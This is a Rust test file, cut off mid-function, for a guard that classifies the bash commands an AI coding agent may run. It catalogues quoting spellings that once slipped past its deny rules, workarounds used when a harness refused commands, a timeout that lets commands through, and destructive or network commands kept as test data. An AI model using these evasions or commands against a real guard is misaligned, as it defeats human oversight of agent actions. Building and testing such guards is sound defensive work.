/// Test: `git_is_only_a_git_command_in_command_position`,
/// `git_in_command_position_is_still_a_git_command`.
fn command_runs_git(command: &str) -> bool {
    split_shell_segments(command)
        .iter()
        .any(|segment| shell_lex::git_subcommand(segment.trim()).is_some())
}

/// The allow side of #6982: `git` inside a longer token is not a git command.
///
/// Why: engineers in isolation worktrees reported `for` loops over
/// `crates/trusty-git-analytics/**` refused for "naming git". A classifier
/// that answered on the substring would deny every row here — a directory
/// name, a dotfile, a hostname, a word that merely contains the letters, and
/// a compound command quoted into prose.
/// What: asserts [`command_runs_git`] is `false` for each.
/// Test: itself.
#[test]
fn git_is_only_a_git_command_in_command_position() {
    for command in [
        // A path component, in the three shapes the issue reported.
        "ls crates/trusty-git-analytics/src",
        "for f in crates/trusty-git-analytics/src/*.rs; do printf '%s' \"$f\"; done",
        "cargo test -p trusty-git-analytics --no-fail-fast",
        // A dotfile whose name starts with the letters.
        "cat .gitignore",
        "grep -n target .gitignore",
        // A hostname that contains them.
        "echo https://github.com/bobmatnyc/trusty-tools",
        // A longer word that contains them.
        "printf '%s' digit-legit-gitignore",
        // Quoted prose — including a compound command quoted into an argument,
        // which the quote-aware split must not treat as syntax.
        "echo 'git status'",
        "echo \"cd x && git checkout -- .\"",
        // #6982 (2026-09-10): an argument whose TEXT contains the letters —
        // a grep pattern, a perl substitution, and a pgrep pattern inside a
        // command substitution. All three were refused by the harness with no
        // git command present anywhere.
        "grep -n 'git ls-remote' README.md",
        "perl -pi -e 's/gitlab/github/g' notes.md",
        "tm wait --for run --pid $(pgrep -f 'git-upload-pack')",
    ] {
        assert!(
            !command_runs_git(command),
            "no segment of this runs git as a command word: {command}"
        );
    }
}

/// The deny side of #6982: every position that IS a command word still counts.
///
/// Why: the allow side above is only safe if it narrows position, not
/// recognition. Each row here is a real git invocation the guard denied
/// before, in one of the positions a command word can occupy — first token of
/// a pipeline segment, after a composition operator, behind a wrapper or an
/// env-assignment prefix, or spelled as an absolute path.
/// What: asserts [`command_runs_git`] is `true` for each.
/// Test: itself.
#[test]
fn git_in_command_position_is_still_a_git_command() {
    for command in [
        // First token.
        "git worktree remove .claude/worktrees/agent-x",
        // After each composition operator.
        "cd crates/trusty-git-analytics && git checkout -- .",
        "echo a | git apply -",
        "true; git commit -m wip",
        "false || git reset --hard",
        // Behind a wrapper or an env-assignment prefix.
        "env git status",
        "sudo git clean -fdx",
        "command git apply -",
        "exec git reset --hard",
        "GIT_DIR=/tmp/x git status",
        // Spelled as an absolute path.
        "/usr/bin/git status",
        // A `-C` naming a path that itself contains the letters.
        "git -C crates/trusty-git-analytics apply p.diff",
        // #6982 (2026-09-10): the substitutes engineers reached for when the
        // harness refused a plain `git diff` are still git commands here, so
        // the rules that matter still see them.
        "git --no-pager diff --stat",
        "git -C /repo/.claude/worktrees/agent-x diff --stat",
        "git show 3350be5 -- crates/trusty-mpm/src/lib.rs",
    ] {
        assert!(
            command_runs_git(command),
            "git is the command word of a segment here: {command}"
        );
    }
}

/// Every command shape the Claude Code harness refused inside an isolation
/// worktree, as reported on #6982 between 2026-09-07 and 2026-09-10.
///
/// Why: the reports keep arriving in new forms rather than converging, and
/// each new form draws a fresh "fix the guard" dispatch to this repository.
/// One table naming the shapes, asserted against the guard that is actually
/// ours, is what settles that: a row here is evidence that `tm` clears the
/// shape, so the refusal came from the harness. The catalogue with the working
/// substitute for each row is `docs/reference/worktree-discipline.md`.
/// What: the literal commands, transcribed from the issue thread. Interpreter
/// heredocs carry real newlines because the guard frames heredoc bodies.
/// Test: `harness_refused_shapes_stay_classifiable_here`.
const HARNESS_REFUSED_SHAPES: &[&str] = &[
    // Read-only git, in the argument shapes reported: a three-dot range, a
    // `--cached` pathspec, a two-commit range, a `..` log range, an explicit
    // `-C`, the `--no-pager` workaround, a `$(git …)` pathspec, and a git
    // command inside BASE-AGENT's redirect-then-echo gate idiom.
    "git diff origin/main...HEAD --stat",
    // #7368: reported again as a too-narrow read-only-git allowlist here; this
    // guard has no `git diff` rule to widen, so the row joins the corpus.
    "git diff main..HEAD -- docs/",
    "git diff --cached -- crates/trusty-mpm/src/lib.rs",
    "git diff HEAD~2 HEAD -- crates/trusty-mpm/src/lib.rs",
    "git log origin/main..3350be5",
    "git -C . status --short",
    "git --no-pager diff --stat",
    "git grep -n fixture -- $(git diff --name-only origin/main...HEAD)",
    "git commit -F /tmp/msg.txt > /tmp/out.txt 2>&1; echo EXIT=$?",
    // A repo script invoked through an interpreter, relative and absolute.
    "bash scripts/check_line_cap.sh",
    "bash /repo/scripts/check_line_cap.sh",
    // An interpreter handed a program: as a file, as `-e`, and as a heredoc.
    "awk -f /tmp/prog.awk /tmp/build.log",
    "sed -f /tmp/prog.sed notes.md",
    "node -e 'console.log(1)'",
    "python3 - <<'PY'\nprint(1)\nPY",
    "awk -f /dev/stdin <<'AWK'\n{ print }\nAWK",
    "cat >> crates/trusty-mpm/tests/tools.rs <<'EOF'\nfn x() {}\nEOF",
    // Shell constructs: loops, a pipeline status read, an xargs pipe, a
    // variable-built path, an env assignment computed from `$PWD`, a `cd`
    // prefix, and a command substitution feeding an argument.
    "for f in crates/trusty-git-analytics/src/collect/jira/*.rs; do printf '%s\\n' \"$f\"; done",
    "for i in $(seq 20); do cargo test -p trusty-mpm; done",
    "for n in 102 124; do sed -n \"$((n - 8)),$((n + 8))p\" src/lib.rs; done",
    "cargo test -p trusty-mpm | tail -5; echo ${PIPESTATUS[0]}",
    "ls crates | xargs grep -l fixture",
    "sed -n '/running/,$p' \"$SP/full.txt\"",
    "export TD=/repo/target-worktree && cargo check -p trusty-mpm",
    "CARGO_TARGET_DIR=$PWD/target-worktree cargo check -p trusty-mpm",
    "cd /repo/.claude/worktrees/agent-x && git diff --stat",
    "S=/repo/fixtures && ./tm hook --pm-guard < $S/p1.json",
    "tm wait --for run --pid $(pgrep -f cargo)",
    // An argument whose text merely contains `git`, with no git command.
    "grep -n 'git ls-remote' README.md",
    "perl -pi -e 's/gitlab/github/g' notes.md",
];

/// #6982: the guard can say what each harness-refused shape would run.
///
/// Why: the harness refuses these as "too complex to verify that it stays
/// inside the worktree" and "cannot be shown not to be git" — the same
/// question [`unclassifiable_command`] answers, from the ABSOLUTE band a
/// dispatched subagent actually reaches. A `None` here is the whole finding of
/// this issue in mechanical form: the shape is classifiable, so a further fix
/// routed to this guard would be routed to the wrong codebase.
/// What: asserts [`unclassifiable_command`] is `None` for every row of
/// [`HARNESS_REFUSED_SHAPES`].
/// Test: itself.
#[test]
fn harness_refused_shapes_stay_classifiable_here() {
    for command in HARNESS_REFUSED_SHAPES {
        assert_eq!(
            unclassifiable_command(command),
            None,
            "the harness refused this as unverifiable; this guard must still \
             establish what it runs: {command:?}"
        );
    }
}

/// #6982: `$'…'` is the one reported shape this guard also refuses.
///
/// Why: the catalogue above would read as "the harness is wrong about
/// everything" without this row. `$'…'` quoting is refused here too, for a
/// reason of our own that predates the issue (#6660): the lexer cannot decode
/// it, so `sh -c $'git worktree remove x'` reads as `$git` and matches no
/// rule. An engineer who hits it in a worktree should rewrite the quoting
/// rather than report it as another harness misfire.
/// What: asserts the ANSI-C row denies with [`ANSI_C_QUOTING_REASON`] while a
/// plain-quoted spelling of the same command classifies.
/// Test: itself.
#[test]
fn ansi_c_quoting_is_refused_by_this_guard_too() {
    assert_eq!(
        unclassifiable_command(r"grep -n $'\tfixture' README.md"),
        Some(ANSI_C_QUOTING_REASON)
    );
    assert_eq!(
        unclassifiable_command(r"grep -n '\tfixture' README.md"),
        None
    );
}

/// #7368: every read-only `git diff` spelling the issue reports is allowed.
///
/// Why: the issue reads the refusal of `git diff main..HEAD -- docs/` as a
/// too-narrow read-only-git allowlist here. This guard has no `git diff` rule
/// to widen — it classifies `git` by subcommand and only `apply` denies — so
/// the rows below already pass and the refusal belongs to the
/// [`HARNESS_REFUSED_SHAPES`] family instead. The table is the mechanical form
/// of that finding, and it stops a later rule from quietly denying a read.
/// What: asserts both bands answer allow — [`unclassifiable_command`], the
/// ABSOLUTE band a dispatched subagent reaches, and [`evaluate_bash_command`],
/// the PM classifier.
/// Test: itself.
#[test]
fn readonly_git_diff_pathspecs_are_allowed() {
    for command in [
        "git diff main..HEAD -- docs/",
        "git diff origin/main..HEAD -- docs/",
        "git diff origin/main...HEAD -- docs/",
        "git diff --stat main..HEAD -- docs/",
        "git diff --cached -- docs/",
        "git diff HEAD~2 HEAD -- docs/",
        "git --no-pager diff main..HEAD -- docs/",
        "git -C /repo diff main..HEAD -- docs/",
    ] {
        assert_eq!(
            unclassifiable_command(command),
            None,
            "read-only diff must stay classifiable: {command}"
        );
        assert_eq!(
            evaluate_bash_command(command),
            None,
            "read-only diff must stay allowed: {command}"
        );
    }
}

/// #7374: a quoted command path with spaces gets the unquoted decision.
///
/// Why: the guard read `"/Applications/Google Chrome.app/…/Google Chrome"` as
/// the fragment `Google`, because the command name was resolved by
/// `split_whitespace`. The space-free control row is what makes this a claim
/// about AGREEMENT rather than about one string.
/// What: asserts the issue's literal command allows, in both quote spellings,
/// and that the equivalent space-free path allows too.
/// Test: itself.
#[test]
fn a_quoted_command_path_with_spaces_gets_the_unquoted_decision() {
    let unquoted = "/Applications/GoogleChrome.app/Contents/MacOS/GoogleChrome --headless";
    for command in [
        r#""/Applications/Google Chrome.app/Contents/MacOS/Google Chrome" --headless"#,
        r#"'/Applications/Google Chrome.app/Contents/MacOS/Google Chrome' --headless"#,
    ] {
        assert_eq!(unclassifiable_command(command), None, "{command}");
        assert_eq!(
            evaluate_bash_command(command),
            evaluate_bash_command(unquoted),
            "quoted and unquoted spellings must agree: {command}"
        );
        assert_eq!(evaluate_bash_command(command), None, "{command}");
    }
}

/// #7374: no quoting spelling buys a forbidden verb an exemption.
///
/// Why: the fix is "resolve the program bash would exec", not "strip quotes and
/// allow". Three spellings were slipping the deny for the same reason — a
/// quoted path read as `My`, split quoting read as the literal `s"e"d`, a
/// backslash-escaped space read as `my\` — and each is closed by lexing rather
/// than by naming the spelling.
/// What: asserts every spelling denies with its own reason, and that the
/// false-DENY direction — a benign program under a directory named `make` —
/// now allows.
/// Test: itself.
#[test]
fn a_quoted_path_to_a_forbidden_verb_is_still_refused() {
    for command in [
        r#""/Applications/My Tools/sed" -i s/a/b/ f"#,
        r#"'/Applications/My Tools/patch' -p1 x"#,
        r#""/Applications/My Tools/awk" -i inplace '{print}' f"#,
        // #7374 round 2: split across adjacent quote fragments, and a
        // backslash-escaped space — both invisible to a whitespace scan.
        r#"s"e"d -i s/a/b/ f"#,
        r#"'se'"d" -i s/a/b/ f"#,
        r#""se"'d' -i s/a/b/ f"#,
        r"/opt/my\ tools/sed -i x f",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            Some(SHELL_EDIT_REASON),
            "a quoted path must not hide the verb: {command}"
        );
    }
    assert_eq!(
        evaluate_bash_command(r#"c"u"rl http://x"#),
        Some(NETWORK_REASON)
    );
    assert_eq!(
        evaluate_bash_command(r#""/opt/My Tools/npm" test"#),
        Some(BUILD_TEST_REASON)
    );
    assert_eq!(
        evaluate_bash_command(r#"n"p"m test"#),
        Some(BUILD_TEST_REASON)
    );
    assert_eq!(evaluate_bash_command(r#""/opt/make tools/echo" hi"#), None);
}

/// #7399: a git `--output` option writes a file and is refused as one.
///
/// Why: `git diff --output=/tmp/o.diff` puts the same bytes on disk that
/// `git diff > /tmp/o.diff` does, but carries no `>`, so
/// [`has_file_write_redirection`] never saw it and the write boundary
/// (ADR-0044, ADR-0048) had a hole a PM could walk through. `--output` is a
/// git DIFF option, so the rows below cover every subcommand that generates a
/// diff, both spellings git accepts, and the wrapper and global-flag
/// positions that hid other git verbs before.
/// What: asserts each spelling denies with [`SHELL_EDIT_REASON`] — the same
/// reason a `>` redirection denies with — and that the denial names the file,
/// so the routing hint points at the written path rather than falling back.
/// Test: itself.
#[test]
fn git_diff_output_flag_is_refused_as_a_file_write() {
    for command in [
        "git diff --output=/tmp/o.diff",
        "git diff --output=/tmp/o.diff origin/main...HEAD",
        "git diff --output /tmp/o.diff origin/main...HEAD",
        "git diff origin/main...HEAD --output=/tmp/o.diff -- docs/",
        "git --no-pager diff --output=/tmp/o.diff",
        "git -C /repo diff --output /tmp/o.diff",
        "git log -1 --output=/tmp/log.txt",
        "git show HEAD --output=/tmp/show.txt",
        "git format-patch -1 --output=/tmp/p.patch",
        r#"git diff --output="/tmp/my out.diff""#,
        "sh -c 'git diff --output=/tmp/o.diff'",
        "cargo check -p trusty-mpm && git diff --output=/tmp/o.diff",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            Some(SHELL_EDIT_REASON),
            "a git --output option is a file write: {command}"
        );
    }
    assert_eq!(
        extract_shell_edit_target("git diff --output=/tmp/o.diff"),
        Some("/tmp/o.diff".to_string())
    );
    assert_eq!(
        extract_shell_edit_target("git diff --output /tmp/o.diff HEAD"),
        Some("/tmp/o.diff".to_string())
    );
}

/// #7399 round 2: `-o`, `--output-directory` and `bundle create` write too.
///
/// Why: the round-1 rule matched only `--output`, and a critic ran the three
/// gaps against git 2.54.0 in a scratch repo: `git format-patch -o <dir> -1
/// HEAD` wrote `0001-init.patch`, `git format-patch --output-directory=<dir>
/// -1 HEAD` wrote a patch, `git archive -o <file> HEAD` wrote a 10KB tar. Two
/// more writes carry no option at all — a bare `git format-patch` drops patch
/// files into the working directory, and `git bundle create <file>` names its
/// output as a positional.
/// What: asserts every write spelling denies with [`SHELL_EDIT_REASON`], and
/// that the read-only siblings still allow — `--stdout`, an archive to stdout,
/// `git diff -o` (a revision there), and `git clone -o` (the origin remote).
/// Test: itself.
#[test]
fn git_short_output_options_are_refused_as_file_writes() {
    for command in [
        "git format-patch -o /tmp/d -1 HEAD",
        "git format-patch -1 -o/tmp/d HEAD",
        "git format-patch --output-directory=/tmp/d -1 HEAD",
        "git format-patch --output-directory /tmp/d -1 HEAD",
        "git format-patch -1 HEAD",
        "git archive -o /tmp/a.tar HEAD",
        "git archive -o/tmp/a.tar HEAD",
        "git archive --output=/tmp/a.tar HEAD",
        "git bundle create /tmp/x.bundle HEAD",
        "git bundle create -q /tmp/x.bundle --all",
        "git -C /repo format-patch -o /tmp/d -1 HEAD",
        "sh -c 'git archive -o /tmp/a.tar HEAD'",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            Some(SHELL_EDIT_REASON),
            "a git write option is a file write: {command}"
        );
    }
    for command in [
        "git format-patch --stdout -1 HEAD",
        "git format-patch -1 HEAD --stdout",
        "git archive --format=tar HEAD | tar -t",
        "git bundle create - HEAD",
        "git bundle verify /tmp/x.bundle",
        "git diff -o /tmp/o.diff HEAD",
        "git clone -o upstream https://x/y.git",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            None,
            "a read-only spelling must stay allowed: {command}"
        );
    }
    assert_eq!(
        extract_shell_edit_target("git archive -o /tmp/a.tar HEAD"),
        Some("/tmp/a.tar".to_string())
    );
}

/// #7399: the read-only `git diff` shapes stay allowed beside that deny.
///
/// Why: the deny above must match the OPTION, not its prefix.
/// `--output-indicator-new=+` changes one character of the patch body and
/// writes nothing; a `--output=…` past the `--` separator is a pathspec git
/// never parses as an option (verified against git 2.x — no file appears).
/// `git diff --no-index a b` between two readable paths is a pure read and is
/// the shape #7368 already pinned as allowed.
/// What: asserts each row still allows, in both bands —
/// [`unclassifiable_command`] and [`evaluate_bash_command`].
/// Test: itself.
#[test]
fn git_diff_read_only_shapes_survive_the_output_deny() {
    for command in [
        "git diff --no-index /tmp/a.txt /tmp/b.txt",
        "git diff --stat",
        "git diff -- docs/",
        "git diff --output-indicator-new=+",
        "git diff --output-indicator-old=- --stat main..HEAD",
        "git diff -- --output=/tmp/o.diff",
        "git log --oneline -5",
        "git show HEAD --stat",
    ] {
        assert_eq!(
            unclassifiable_command(command),
            None,
            "read-only diff must stay classifiable: {command}"
        );
        assert_eq!(
            evaluate_bash_command(command),
            None,
            "read-only diff must stay allowed: {command}"
        );
    }
}

/// #7399: a git segment the guard cannot lex loses no existing deny.
///
/// Why: the `--output` rule reads its answer from a shlex split, which fails
/// on unbalanced quotes. The failure direction must be "no NEW deny", never
/// "an existing deny becomes an allow" — a bypass that would be worse than
/// the hole being closed.
/// What: asserts the unlexable spellings of already-denied shapes still deny,
/// and that the unlexable `--output` spelling is merely no worse than before
/// the fix (it allows here, as it did before, and bash refuses to run an
/// unterminated quote at all).
/// Test: itself.
#[test]
fn an_unlexable_git_segment_keeps_every_deny_it_already_had() {
    assert_eq!(
        evaluate_bash_command("git diff '/tmp/o.diff > /tmp/w.diff"),
        Some(SHELL_EDIT_REASON)
    );
    assert_eq!(
        evaluate_bash_command("sed -i s/a/b/ '/tmp/f.rs"),
        Some(SHELL_EDIT_REASON)
    );
    assert_eq!(
        shell_lex::git_file_write_target("git diff --output='/tmp/o.diff"),
        None,
        "an unbalanced segment withholds the new deny rather than granting one"
    );
    assert_eq!(
        shell_lex::git_file_write_target("git archive -o '/tmp/a.tar"),
        None,
        "the round-2 spellings inherit the same withhold-only failure"
    );
}

// #7399: the write boundary decides on `shell_write_targets`, so a redirect
// and a git write option must both resolve to the file they name.
#[test]
fn shell_write_targets_reads_redirects_and_git_output() {
    for (command, target) in [
        ("echo hi > /tmp/o.diff", "/tmp/o.diff"),
        ("cat a >> /tmp/o.diff", "/tmp/o.diff"),
        ("git diff --output=/tmp/o.diff HEAD~1 HEAD", "/tmp/o.diff"),
        ("git diff --output /tmp/o.diff HEAD", "/tmp/o.diff"),
        ("git -C /repo log -1 --output=/tmp/l.txt", "/tmp/l.txt"),
        ("git show HEAD --output=/tmp/s.txt", "/tmp/s.txt"),
        ("git format-patch -o /tmp/d -1 HEAD", "/tmp/d"),
        ("git archive -o /tmp/a.tar HEAD", "/tmp/a.tar"),
        ("git bundle create /tmp/x.bundle HEAD", "/tmp/x.bundle"),
        (
            "cargo check -p trusty-mpm && git diff --output=/tmp/o.diff",
            "/tmp/o.diff",
        ),
    ] {
        assert_eq!(
            shell_write_targets(command, &|_| false),
            Ok(vec![target.to_string()]),
            "{command}"
        );
    }
}

// #7399: the boundary must not deny a read. Everything here either writes
// nothing or names its file in a position that can also be a read.
#[test]
fn shell_write_targets_ignores_reads() {
    for command in [
        "git diff HEAD~1 HEAD",
        "git diff --no-index /tmp/a.txt /tmp/b.txt",
        "git diff --stat -- docs/",
        "git diff --output-indicator-new=+",
        "git format-patch --stdout -1 HEAD",
        "git bundle create - HEAD",
        "cargo test -p trusty-mpm 2>&1",
        "echo hi > /dev/null",
        // The sed/awk trailing token is a routing HINT, never a write the
        // boundary may act on: `sed -n` only reads this file.
        "sed -n '1,5p' /tmp/f.rs",
        "git apply /tmp/f.patch",
        // Unlexable: withholds, never invents, a target.
        "git diff --output='/tmp/o.diff",
    ] {
        assert!(
            shell_write_targets(command, &|_| false).is_ok_and(|t| t.is_empty()),
            "{command} -> {:?}",
            shell_write_targets(command, &|_| false)
        );
    }
    // A write that names no readable path still denies through
    // `classify_bash_segment`; it just gives the boundary nothing to place.
    assert_eq!(
        shell_write_targets("git diff --output", &|_| false),
        Ok(Vec::new())
    );
    assert_eq!(
        evaluate_bash_command("git diff --output"),
        Some(SHELL_EDIT_REASON)
    );
}

// #8468 option B: every composition segment that names a write must be
// judged, not only the first one found across the whole command. Before the
// fix, a benign first write (`notes.md`) hid a later source write
// (`crates/x/src/lib.rs`) from the boundary entirely.
#[test]
fn shell_write_targets_collects_every_segments_write() {
    assert_eq!(
        shell_write_targets(
            "echo hi > notes.md && echo bye > crates/x/src/lib.rs",
            &|_| false
        ),
        Ok(vec![
            "notes.md".to_string(),
            "crates/x/src/lib.rs".to_string()
        ])
    );
    // A `cd` segment's own redirect is a write like any other segment's.
    assert_eq!(
        shell_write_targets("cd . > crates/x/src/lib.rs", &|_| false),
        Ok(vec!["crates/x/src/lib.rs".to_string()])
    );
}

// #7399 review, HIGH: `redirection_target` was the one copy of the redirect
// scan that never learned #5356's heredoc skip, and `split_shell_segments_raw`
// keeps the operator line, the body and the terminator as ONE segment (#6946).
// A `>` in here-document PROSE would therefore have named a write target and
// driven a hard ADR-0044 deny on a command that writes nothing.
#[test]
fn shell_write_targets_ignores_a_heredoc_body_redirect() {
    for command in [
        "cat <<'EOF'\nsee: git diff > crates/x/src/lib.rs\nEOF",
        "python3 <<'PY'\nprint([k for k in d if len(k) > 3])\nPY",
        "cat <<EOF\nthe pipeline is read -> parse -> write\nEOF",
    ] {
        assert_eq!(
            shell_write_targets(command, &|_| false),
            Ok(Vec::new()),
            "{command}"
        );
        assert_eq!(extract_shell_edit_target(command), None, "{command}");
        assert_eq!(evaluate_bash_command(command), None, "{command}");
    }
    // The skip must not fail open: only the BODY is data. A redirect on the
    // operator line, or after the terminator, still names its file — the
    // mirror of `has_file_write_redirection_detects_redirect_on_a_heredoc_operator_line`.
    assert_eq!(
        shell_write_targets("python3 <<'PY' > out.rs\nprint(1)\nPY", &|_| false),
        Ok(vec!["out.rs".to_string()])
    );
    assert_eq!(
        shell_write_targets("python3 <<'PY'\nprint(1)\nPY\necho done > f.rs", &|_| false),
        Ok(vec!["f.rs".to_string()])
    );
}

// ── #7497: the disk-usage half of the worktree-add gate ──────────────────────

/// Why (#7497): the disk rule reads the SAME targets the temp-root rule does,
///      so the shared resolver has to survive `cd` and `git -C` intact.
/// What: both forms resolve to the same absolute target, and a relative target
///      resolves against the hook's working directory.
/// Test: this test.
#[test]
fn worktree_add_targets_resolves_cd_and_dash_c() {
    let cwd = Path::new("/projects/example-repo");
    assert_eq!(
        worktree_add_targets("cd /srv/base && git worktree add wt-foo", cwd),
        vec![PathBuf::from("/srv/base/wt-foo")]
    );
    assert_eq!(
        worktree_add_targets("git -C /srv/base worktree add wt-foo", cwd),
        vec![PathBuf::from("/srv/base/wt-foo")]
    );
    assert_eq!(
        worktree_add_targets("git worktree add .claude/worktrees/wt-x", cwd),
        vec![PathBuf::from(
            "/projects/example-repo/.claude/worktrees/wt-x"
        )]
    );
}

/// Why (#7497): gating `list`/`remove`/`prune` would block reading and cleanup
///      on exactly the full disk where an operator needs both most.
/// What: no `worktree add` means no targets, so nothing is measured and nothing
///      can be denied.
/// Test: this test.
#[test]
fn worktree_list_and_remove_produce_no_disk_targets() {
    let cwd = Path::new("/projects/example-repo");
    for cmd in [
        "git worktree list",
        "git worktree remove .claude/worktrees/wt-x",
        "git worktree prune",
        "cargo test -p trusty-mpm",
    ] {
        assert!(
            worktree_add_targets(cmd, cwd).is_empty(),
            "`{cmd}` must not be gated on disk usage"
        );
    }
}

/// Why (#7497): the rule must not sample the disk for the overwhelming
///      majority of Bash calls, which create no worktree.
/// What: an empty target list never invokes the measurement closure.
/// Test: this test.
#[test]
fn no_targets_means_no_measurement() {
    let called = std::cell::Cell::new(false);
    let reason = super::disk_usage::refusal_for_targets(&[], |_| {
        called.set(true);
        Some("denied".to_string())
    });
    assert!(reason.is_none());
    assert!(!called.get(), "an empty target list must measure nothing");
}

/// Why (#7497): a command can add several worktrees; the first one that would
///      overfill the disk has to stop the whole call.
/// What: the second target refuses, and that refusal is what comes back.
/// Test: this test.
#[test]
fn the_first_refusing_target_wins() {
    let targets = vec![PathBuf::from("/ok/wt-a"), PathBuf::from("/full/wt-b")];
    let reason = super::disk_usage::refusal_for_targets(&targets, |p| {
        p.starts_with("/full").then(|| "over threshold".to_string())
    });
    assert_eq!(reason.as_deref(), Some("over threshold"));
}

/// #8439: `classify_bash_segment` and the worktree-add walker do not read an
/// unknown git global option as "not this verb" — every later token is a
/// candidate subcommand, so the deny still fires.
/// Test: itself.
#[test]
fn an_unknown_git_global_option_does_not_hide_a_denied_verb() {
    for command in [
        "git --shallow-file x apply p.diff",
        "git --shallow-file status diff --output=/tmp/o.diff",
    ] {
        assert!(
            evaluate_bash_command(command).is_some(),
            "must deny: {command}"
        );
    }
    assert_eq!(
        extract_shell_edit_target("git --shallow-file x diff --output=/tmp/o.diff").as_deref(),
        Some("/tmp/o.diff")
    );
    assert_eq!(
        evaluate_worktree_add_command(
            "git --shallow-file x worktree add /tmp/wt",
            Path::new("/Users/x/proj")
        ),
        Some(WORKTREE_TMP_REASON)
    );
}

/// `prefix`, then `unit` repeated while the command stays within the egress
/// guard's 64 KiB cap (#9720).
fn filled_9720(prefix: &str, unit: &str) -> String {
    let mut command = prefix.to_string();
    while command.len() + unit.len() <= 65_536 {
        command.push_str(unit);
    }
    command
}

/// The #9720 payloads, each near the 64 KiB cap: the one-line `<<` run, the
/// issue's `time eval` x12 repro, a run of terminated bodies, and arithmetic
/// shifts followed by many lines, behind `time eval` x12.
fn dense_heredoc_payloads_9720() -> [(&'static str, String); 4] {
    let eval = "time eval ".repeat(12);
    let shifts = format!("echo $((1{}))", "<<a".repeat(4_000));
    [
        ("one line of `<<x a.b `", filled_9720("", "<<x a.b ")),
        (
            "`time eval` x12 + `<<x a.b `",
            filled_9720(&eval, "<<x a.b "),
        ),
        (
            "terminated `cat <<x` bodies",
            filled_9720("", "cat <<x\na\nx\n"),
        ),
        (
            "`time eval` x12 + 4 000 shifts + newlines",
            filled_9720(&format!("{eval}{shifts}"), "\n"),
        ),
    ]
}

/// The bound on a #9720 verdict: ten times the slowest payload's 0.48 s EVO
/// debug-build time after the fix, and below the hook's 10 s timeout.
const DENSE_BOUND_9720: std::time::Duration = std::time::Duration::from_secs(5);

/// 🔴 #9720: the pm-guard classifier judges each dense here-document payload
/// within the bound. Each one took 1.5 to 16 s on EVO before the fix, and a
/// hook killed at its timeout lets the command through.
#[test]
fn evaluate_bash_command_judges_dense_heredocs_in_bounded_time_9720() {
    for (name, command) in dense_heredoc_payloads_9720() {
        let (send, recv) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            let _ = send.send(evaluate_bash_command(&command));
        });
        let verdict = recv.recv_timeout(DENSE_BOUND_9720);
        assert!(
            verdict.is_ok(),
            "{name}: no verdict within {DENSE_BOUND_9720:?}"
        );
    }
}

/// #9720 measurement probe, not a gate: prints each scan layer's time on the
/// dense payloads.
#[test]
#[ignore = "timing probe for #9720; run with --nocapture"]
fn heredoc_density_timings_9720_profile() {
    use crate::commands::egress_guard::{Verdict, decide};
    use crate::commands::egress_guard_families::FamilyTable;
    use std::time::Instant;
    for (name, command) in dense_heredoc_payloads_9720() {
        let t = Instant::now();
        let ops = super::credential_print::heredoc_operators(&command).len();
        let walk = t.elapsed();
        let t = Instant::now();
        let spans = super::heredoc::HeredocBodies::scan(&command).data().len();
        let scan = t.elapsed();
        let t = Instant::now();
        let pm = evaluate_bash_command(&command).is_some();
        let pm_time = t.elapsed();
        let t = Instant::now();
        let read =
            Ok(serde_json::json!({ "tool_name": "Bash", "tool_input": { "command": command } }));
        let egress = decide(&read, &FamilyTable::builtin()) == Verdict::Allow;
        let egress_time = t.elapsed();
        println!(
            "9720-probe {name}: bytes={} ops={ops} data={spans} walk={walk:?} scan={scan:?} \
             pm={pm_time:?} (deny={pm}) egress={egress_time:?} (allow={egress})",
            command.len(),
        );
    }
}

/// 🔴 #14108: a file change is the answer only when nothing else in the command
/// is refused, wherever the two stand.
#[test]
fn a_refused_program_beside_a_file_change_gives_its_own_reason_14108() {
    let edits = [
        "sed -i s/a/b/ f",
        "awk -i inplace '{print}' f",
        "patch -p1",
        "git apply x.patch",
        "git diff --output=x",
        "echo a > f",
    ];
    for edit in edits {
        assert_eq!(
            evaluate_bash_command(edit),
            Some(SHELL_EDIT_REASON),
            "{edit}"
        );
        for (program, reason) in [
            ("make all", BUILD_TEST_REASON),
            ("npm test", BUILD_TEST_REASON),
            ("curl http://x.test", NETWORK_REASON),
        ] {
            for command in [
                format!("{edit}\n{program}"),
                format!("{program}\n{edit}"),
                format!("{edit}\nrepeat 2 {{ {program} }}"),
                format!("{edit}\n({program})"),
                format!("{edit}\necho \"$({program})\""),
            ] {
                assert_eq!(evaluate_bash_command(&command), Some(reason), "{command:?}");
            }
        }
    }
    for command in [
        "sed -i \"$(make)\" f",
        "git apply \"$(make)\"",
        "echo \"$(sed -i s/a/b/ f; make all)\"",
        "cat <<EOF > f\n$(make)\nEOF",
        "sed \\\n-i s/a/b/ f; make",
        "make all > f",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            Some(BUILD_TEST_REASON),
            "{command:?}"
        );
    }
}

/// The text behind an opener with no close is judged by its commands; one that
/// names no refused program stays a file change.
#[test]
fn an_unclosed_substitution_is_judged_by_its_commands_14108() {
    for command in [
        "echo $(make all",
        "echo `make all",
        "echo $(echo $(make all",
        "echo $(true; make)",
        "echo $(\nmake\n)",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            Some(BUILD_TEST_REASON),
            "{command:?}"
        );
    }
    for command in [
        "echo $(ls",
        "x=$( (ls 2>/dev/null; pwd) | sort )",
        "x=$(case \"$#\" in\n1) ls;;\nesac)",
        "x=$(\nls\n)",
    ] {
        assert_eq!(
            evaluate_bash_command(command),
            Some(SHELL_EDIT_REASON),
            "{command:?}"
        );
    }
}

/// Fail-open check (#14108): what the guard stops reading is refused for good,
/// not as a file change a budget allows.
#[test]
fn nesting_past_the_cap_is_no_file_change_14108() {
    use super::substitution_verdicts::CLASSIFY_WORK_REASON;
    let levels = MAX_SUBSTITUTION_DEPTH + 2;
    let nested = format!("echo {}ls{}", "$(echo ".repeat(levels), ")".repeat(levels));
    let work = std::cell::Cell::new(0);
    let found = evaluate_bash_command_inner(&nested, Walk::new(&work));
    assert_eq!(found, Some(CLASSIFY_WORK_REASON));
    assert!(substitutions::heredoc_expansions(&nested_shells(levels)).is_none());
    let found = evaluate_bash_command_inner(&nested_shells(levels), Walk::new(&work));
    assert!(found.is_some_and(|reason| reason != SHELL_EDIT_REASON));
}

/// `levels` here-documents, each run by a shell in the one before.
fn nested_shells(levels: usize) -> String {
